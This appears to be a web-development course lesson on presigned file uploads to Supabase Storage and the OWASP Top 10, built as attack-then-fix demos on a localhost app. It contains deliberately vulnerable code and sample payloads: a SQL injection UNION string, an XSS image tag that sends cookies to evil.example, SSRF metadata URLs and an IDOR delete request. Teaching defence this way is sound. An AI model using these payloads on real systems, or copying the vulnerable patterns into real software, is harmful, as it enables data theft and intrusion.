# Day 25 — File uploads, object storage, web security (OWASP Top 10)

> **Goal:** handle user-uploaded files the way production systems do (object storage + presigned uploads) and learn to attack and defend against the OWASP Top 10. · **Time:** ~5 hours · **You will ship:** a Campus Lost & Found board on Vercel + Supabase Storage

## Why this matters in the real world
Every app eventually accepts files: Practo stores prescriptions, Zomato stores dish photos, banks store KYC documents.
Store them wrong and you get the classic breaches: misconfigured public S3 buckets have exposed millions of Indian
citizens' documents more than once; an "upload profile picture" form that accepted `.php` files has given attackers full
servers. The **OWASP Top 10** is the industry's shared list of the most common web risks — auditors, security reviewers and
interviewers all speak in its terms. Today you will *exploit* each kind of bug on a tiny app you own, then fix it.
That's how security engineers learn: you only truly understand a defence after you've performed the attack.

## Concepts, explained simply

### 1. Why files don't go in your database or your server's disk
Analogy: a library keeps books on shelves (object storage) and only index cards in the catalogue drawer (database).
You don't glue books into the catalogue.

The engineer's version: **object storage** (Amazon S3, Cloudflare R2, Google Cloud Storage, Supabase Storage) stores
blobs by key (`lost-found/2026/12/abc.jpg`) cheaply, durably (multiple copies) and serves them over HTTP/CDN.
Your DB stores only the **key** and metadata. Your app server's disk is wrong because containers are replaced on every
deploy (files vanish) and you can't share a disk across 5 replicas.

### 2. Presigned uploads: the "visitor pass"
If the browser sends a 10 MB photo to your API, which forwards it to storage, the file crosses the network twice and
ties up your server. Instead, your API hands the browser a **presigned URL** — a time-limited, single-purpose permission
("you may PUT one file at exactly this path in the next 2 hours") signed with your secret. The browser uploads directly
to storage. Your secret key never leaves the server.

```mermaid
sequenceDiagram
    participant B as Browser
    participant A as Your API
    participant S as Object storage
    B->>A: POST /uploads {filename, content_type, size}  (logged in)
    A->>A: authz + validate type/size, choose a random key
    A->>S: create signed upload URL for key
    S-->>A: signed URL + token
    A-->>B: {path, token}
    B->>S: PUT file directly (signed)
    B->>A: POST /items {title, image_path}
    A->>S: check object exists, sniff magic bytes
    A-->>B: 201 Created
```

### 3. Never trust the file
- The **filename** is attacker-controlled: `../../etc/passwd`, `<script>.jpg`. Generate your own key (UUID); store the original name only as escaped text.
- The **Content-Type** header and **extension** are lies until proven. Check the file's **magic bytes** (JPEG starts `FF D8 FF`, PNG with `89 50 4E 47`).
- **Size:** enforce limits at the bucket and in your API.
- **Images can carry personal data:** EXIF metadata may include GPS coordinates of a student's hostel room. Strip it.
- **Serve user files from a different domain** (the storage domain) so an uploaded HTML/SVG can't run scripts on your site's origin.

### 4. The OWASP Top 10 (2025 edition)
OWASP updates the list every few years from real breach data. The 2025 list:

| # | Risk | One-line meaning |
|---|---|---|
| A01 | Broken Access Control (now includes SSRF) | users can do/see things they shouldn't |
| A02 | Security Misconfiguration | debug on in prod, public buckets, default passwords |
| A03 | Software Supply Chain Failures | malicious/vulnerable dependencies and build pipelines |
| A04 | Cryptographic Failures | weak/no encryption, bad password storage |
| A05 | Injection | SQL, command, and HTML/JS (XSS) injection |
| A06 | Insecure Design | the plan itself is unsafe (no rate limits on OTP, etc.) |
| A07 | Authentication Failures | weak login, no brute-force protection, session bugs |
| A08 | Software or Data Integrity Failures | trusting unsigned updates, data, webhooks |
| A09 | Security Logging & Alerting Failures | breach happens, nobody notices |
| A10 | Mishandling of Exceptional Conditions | errors that fail open or leak internals |

The mental model behind all of them: **every input is hostile until validated, every action must be authorized, and failure must fail closed.**

## Live example: build it with me
A deliberately vulnerable mini-app, then fixes. Run it **only on localhost**.

```bash
mkdir lostfound-sec && cd lostfound-sec && uv init --python 3.12
uv add "fastapi[standard]" supabase python-dotenv httpx
```

### Attack & fix 1 — Injection (A05): SQL injection
```python
import sqlite3
db = sqlite3.connect(":memory:")
db.execute("CREATE TABLE items (id INTEGER PRIMARY KEY, title TEXT, owner TEXT, secret_note TEXT)")
db.executemany("INSERT INTO items (title, owner, secret_note) VALUES (?,?,?)",
               [("Blue water bottle", "asha", "hostel B-204"), ("Calculator fx-991", "rohan", "call 98xxxx")])

def search_vulnerable(q: str):
    # BAD: user text is pasted INTO the SQL program
    return db.execute(f"SELECT title FROM items WHERE title LIKE '%{q}%'").fetchall()

def search_safe(q: str):
    # GOOD: the SQL is fixed; q is sent separately as DATA, never parsed as SQL
    return db.execute("SELECT title FROM items WHERE title LIKE ?", (f"%{q}%",)).fetchall()

attack = "' UNION SELECT secret_note FROM items --"
print(search_vulnerable(attack))  # [('call 98xxxx',), ('hostel B-204',)]  <- leaked private notes!
print(search_safe(attack))        # []  <- searched for that literal text, found nothing
```
ORMs (Day 23) parameterize for you — until someone writes `text(f"... {user_input}")`. Same bug.

### Attack & fix 2 — Injection (A05): XSS
A finder posts an item titled `<img src=x onerror="fetch('https://evil.example/?c='+document.cookie)">`.
- Vulnerable React: `<div dangerouslySetInnerHTML={{ __html: item.title }} />` — runs the script for every viewer.
- Safe React: `<div>{item.title}</div>` — React escapes text by default.
- If you must render user HTML (rich text), sanitize with DOMPurify, **and** send a Content-Security-Policy header so inline scripts are blocked even if something slips through. HttpOnly cookies (Day 24) stop the cookie theft part.

### Attack & fix 3 — Broken Access Control (A01): IDOR
```python
from fastapi import FastAPI, Depends, HTTPException, Header
app = FastAPI()
ITEMS = {1: {"id": 1, "owner": "asha", "title": "Blue bottle"},
         2: {"id": 2, "owner": "rohan", "title": "Calculator"}}

def current_user(x_user: str = Header()) -> str:   # stand-in for Day 24 session auth
    return x_user

@app.delete("/vuln/items/{item_id}")
def delete_vuln(item_id: int, user: str = Depends(current_user)):
    ITEMS.pop(item_id, None)          # BAD: logged in == allowed. Rohan can delete Asha's item.
    return {"ok": True}

@app.delete("/items/{item_id}")
def delete_safe(item_id: int, user: str = Depends(current_user)):
    item = ITEMS.get(item_id)
    if item is None or item["owner"] != user:   # GOOD: check ownership of THIS object
        raise HTTPException(404, "Not found")    # 404, not 403: don't confirm it exists
    del ITEMS[item_id]
    return {"ok": True}
```
`curl -X DELETE localhost:8000/vuln/items/1 -H 'X-User: rohan'` deletes Asha's post. Insecure Direct Object Reference
is the single most common real-world API bug — always scope queries: `WHERE id = :id AND owner_id = :me`.

### Attack & fix 4 — SSRF (part of A01)
A feature "add item photo from a URL" makes *your server* fetch a URL. Attacker submits `http://169.254.169.254/latest/meta-data/`
(the cloud metadata service) or `http://localhost:5432` and your server fetches internal secrets for them.
```python
import ipaddress, socket
from urllib.parse import urlparse

def is_safe_public_url(url: str) -> bool:
    p = urlparse(url)
    if p.scheme != "https" or not p.hostname:
        return False
    for info in socket.getaddrinfo(p.hostname, 443):          # resolve ALL addresses
        ip = ipaddress.ip_address(info[4][0])
        if ip.is_private or ip.is_loopback or ip.is_link_local or ip.is_reserved:
            return False
    return True
# Also: disable redirects when fetching (httpx follow_redirects=False), or re-check each hop.
```
(DNS can change between the check and the fetch — "DNS rebinding". The robust fix is an egress proxy or network policy that blocks internal ranges.)

### Attack & fix 5 — Exceptional conditions (A10) and misconfiguration (A02)
```python
@app.get("/vuln/item")
def vuln(id: str):
    return ITEMS[int(id)]   # id=abc -> 500 with a stack trace if debug is on in production
```
Fix: validate input types (FastAPI does: `id: int` → 422), run with debug off, return generic error bodies, and log the
details server-side with a request id. And **fail closed**: if the permission service times out, deny — don't allow.

### Presigned uploads with Supabase Storage
In the Supabase dashboard: create a **private** bucket `lost-found`, set a file size limit (e.g. 5 MB) and allowed MIME
types `image/jpeg, image/png, image/webp`.

`uploads.py`:
```python
import os, uuid
from fastapi import FastAPI, Depends, HTTPException
from pydantic import BaseModel, Field
from supabase import create_client
from dotenv import load_dotenv

load_dotenv()
# Service-role key = full access. Server-side ONLY, never shipped to the browser.
sb = create_client(os.environ["SUPABASE_URL"], os.environ["SUPABASE_SERVICE_ROLE_KEY"])
BUCKET = "lost-found"
ALLOWED = {"image/jpeg": "jpg", "image/png": "png", "image/webp": "webp"}
MAGIC = {"jpg": b"\xff\xd8\xff", "png": b"\x89PNG", "webp": b"RIFF"}

app = FastAPI()

def current_user() -> str:          # replace with your Day 24 session dependency
    return "asha"

class UploadReq(BaseModel):
    content_type: str
    size: int = Field(gt=0, le=5 * 1024 * 1024)      # 5 MB max

@app.post("/uploads")
def start_upload(req: UploadReq, user: str = Depends(current_user)):
    ext = ALLOWED.get(req.content_type)
    if ext is None:
        raise HTTPException(415, "Only JPEG, PNG or WebP images")
    path = f"{user}/{uuid.uuid4()}.{ext}"            # OUR key: no user-controlled filename
    signed = sb.storage.from_(BUCKET).create_signed_upload_url(path)
    return {"path": path, "token": signed["token"]}

class ItemIn(BaseModel):
    title: str = Field(min_length=3, max_length=120)
    where_found: str = Field(max_length=200)
    image_path: str

@app.post("/items", status_code=201)
def create_item(item: ItemIn, user: str = Depends(current_user)):
    if not item.image_path.startswith(f"{user}/"):   # can't attach someone else's upload
        raise HTTPException(403, "Not your upload")
    data = sb.storage.from_(BUCKET).download(item.image_path)   # raises if missing
    ext = item.image_path.rsplit(".", 1)[-1]
    if not data.startswith(MAGIC[ext]):              # content must match the claimed type
        sb.storage.from_(BUCKET).remove([item.image_path])
        raise HTTPException(422, "File content is not a valid image")
    # ... INSERT into items table (Postgres) with image_path ...
    return {"ok": True, "image_path": item.image_path}

@app.get("/items/{path:path}/image-url")
def image_url(path: str):
    # Private bucket: give viewers a short-lived signed READ url (here 10 minutes).
    return sb.storage.from_(BUCKET).create_signed_url(path, 600)
```

Browser side (Next.js client component, using the public anon key + Supabase JS):
```ts
import { createClient } from "@supabase/supabase-js";
const supabase = createClient(process.env.NEXT_PUBLIC_SUPABASE_URL!, process.env.NEXT_PUBLIC_SUPABASE_ANON_KEY!);

export async function uploadPhoto(file: File) {
  const res = await fetch("/api/uploads", {
    method: "POST", headers: { "Content-Type": "application/json" },
    body: JSON.stringify({ content_type: file.type, size: file.size }),
  });
  if (!res.ok) throw new Error((await res.json()).detail);
  const { path, token } = await res.json();
  // Upload goes straight to Supabase Storage, not through our server.
  const { error } = await supabase.storage.from("lost-found").uploadToSignedUrl(path, token, file);
  if (error) throw error;
  return path;   // then POST /api/items with this image_path
}
```

### Security headers in one middleware
```python
@app.middleware("http")
async def security_headers(request, call_next):
    resp = await call_next(request)
    resp.headers["Content-Security-Policy"] = "default-src 'self'; img-src 'self' https://*.supabase.co; frame-ancestors 'none'"
    resp.headers["X-Content-Type-Options"] = "nosniff"        # don't guess types (stops HTML-in-.jpg tricks)
    resp.headers["Referrer-Policy"] = "strict-origin-when-cross-origin"
    resp.headers["Strict-Transport-Security"] = "max-age=31536000; includeSubDomains"
    return resp
```

## Today's challenge
**Problem statement:** Lost items on campus are announced in 40 different WhatsApp groups and nobody finds anything.
Build a Lost & Found board where finders post a photo + where they found it, and owners can claim it — without becoming the
next "student data leaked" headline.

**Must have:**
- Login (reuse Day 24), post found item with photo via presigned upload to a **private** Supabase bucket.
- Server-side type/size checks + magic-byte check; random object keys; EXIF stripped (Pillow: re-save without `exif`).
- Only the poster (or a moderator) can edit/delete/mark "returned" — tested with two accounts.
- Every DB query parameterized; no `dangerouslySetInnerHTML`; CSP + `nosniff` headers.
- A `SECURITY.md` listing each OWASP 2025 category and what your app does about it (or "N/A because…").

**Stretch goals:**
- "Claim" flow: claimant answers a private question ("what sticker is on the bottle?") that only the finder sees.
- Rate-limit posts (10/day per user) and reports.
- Run `pip-audit` and `npm audit` in CI and fix findings (A03).

## Step-by-step plan
1. Run the injection, XSS, IDOR and SSRF demos locally; write one sentence per demo on what went wrong.
2. Create the Supabase project + private bucket with size/MIME limits; put keys in `.env` / Vercel env.
3. Build `POST /uploads` and test getting a token with curl.
4. Build the client upload function; upload a real photo; verify the object in the Supabase dashboard.
5. Build `POST /items` with the ownership-of-path check and magic-byte check; try uploading a `.txt` renamed to `.jpg`.
6. Add EXIF stripping (download → Pillow re-encode → upload over the same key) and confirm with `exiftool` that GPS is gone.
7. Add security headers; check them at securityheaders.com after deploy.
8. Write `SECURITY.md`.

## Ship it: deploy + push to GitHub
```bash
git add . && git commit -m "Lost & Found: presigned uploads, authz, OWASP hardening"
gh repo create lost-found --public --source=. --push
vercel env add SUPABASE_URL production
vercel env add SUPABASE_SERVICE_ROLE_KEY production      # server-only, never NEXT_PUBLIC_
vercel env add NEXT_PUBLIC_SUPABASE_URL production
vercel env add NEXT_PUBLIC_SUPABASE_ANON_KEY production
vercel --prod
```
Double-check: `grep -r SERVICE_ROLE .next/static` after `next build` must find nothing. README: architecture diagram of
the upload flow, screenshots, and a link to `SECURITY.md`.

## How professionals do it (going deeper)
- **Defence in depth:** parameterized queries *and* least-privilege DB users; output escaping *and* CSP; app authz checks *and* Postgres Row Level Security (Supabase RLS).
- **Malware scanning:** platforms handling documents run uploaded files through ClamAV or a cloud scanner asynchronously and quarantine until clean.
- **Process images in a sandbox:** image libraries have had remote-code-execution bugs; resize/re-encode in an isolated worker, and keep Pillow updated.
- **Supply chain (A03):** pin dependencies with a lockfile (`uv.lock`, `package-lock.json`), enable Dependabot, review new packages (typosquats like `reqeusts` exist), and use `npm ci` in CI.
- **Logging (A09):** log auth failures, permission denials and admin actions with user id + request id — never passwords or tokens — and alert on spikes.
- **Threat modelling (A06):** before building a feature, ask "how would I abuse this?". E.g. an OTP endpoint without rate limits = free SMS bombing + brute force.
- **Responsible disclosure:** publish a `security.txt` so researchers know how to report bugs to you.

## Check yourself
1. Why are parameterized queries immune to SQL injection while "escaping quotes" is fragile?
<details><summary>Answer</summary>With parameters the SQL text is fixed and compiled separately; user values are sent as data and never parsed as SQL. Escaping tries to neutralize special characters inside the SQL string, and edge cases (encodings, different contexts, forgetting once) break it.</details>

2. Why is it dangerous to use the uploaded file's original filename as the storage key?
<details><summary>Answer</summary>It's attacker-controlled: path traversal (`../`), overwriting other users' files, special characters, HTML in names that later render unsafely, and leaking personal info. Generate your own random key.</details>

3. Your bucket is private but you hand out signed read URLs valid for 30 days. What's the risk?
<details><summary>Answer</summary>Anyone who gets the link (forwarded, logged, cached) can read the file for a month even if the user deletes the post or loses access. Keep signed URLs short-lived and issue them per request after an authz check.</details>

4. What would happen if the service-role key was put in a `NEXT_PUBLIC_` env var?
<details><summary>Answer</summary>It would be bundled into browser JavaScript; anyone could extract it and get full admin access to your Supabase project, bypassing RLS — read/delete all data and files.</details>

5. Why return 404 instead of 403 when a user tries to delete someone else's item?
<details><summary>Answer</summary>403 confirms the item exists, which leaks information (enumeration). 404 reveals nothing; legitimate users never hit this path anyway.</details>

6. A permission-check service times out. Your code catches the exception and continues. Which OWASP category is this, and what's the fix?
<details><summary>Answer</summary>A10 Mishandling of Exceptional Conditions (failing open), leading to broken access control. Fail closed: treat errors as "deny", return 503, and alert.</details>

## Learn more
- OWASP Top 10:2025: https://owasp.org/Top10/2025/
- OWASP Cheat Sheet Series (File Upload, SQL Injection Prevention, XSS Prevention): https://cheatsheetseries.owasp.org/
- OWASP File Upload Cheat Sheet: https://cheatsheetseries.owasp.org/cheatsheets/File_Upload_Cheat_Sheet.html
- Supabase Storage — Python `create_signed_upload_url`: https://supabase.com/docs/reference/python/storage-from-createsigneduploadurl
- Supabase Storage — JS `uploadToSignedUrl`: https://supabase.com/docs/reference/javascript/storage-from-uploadtosignedurl
- MDN — Content Security Policy: https://developer.mozilla.org/en-US/docs/Web/HTTP/CSP
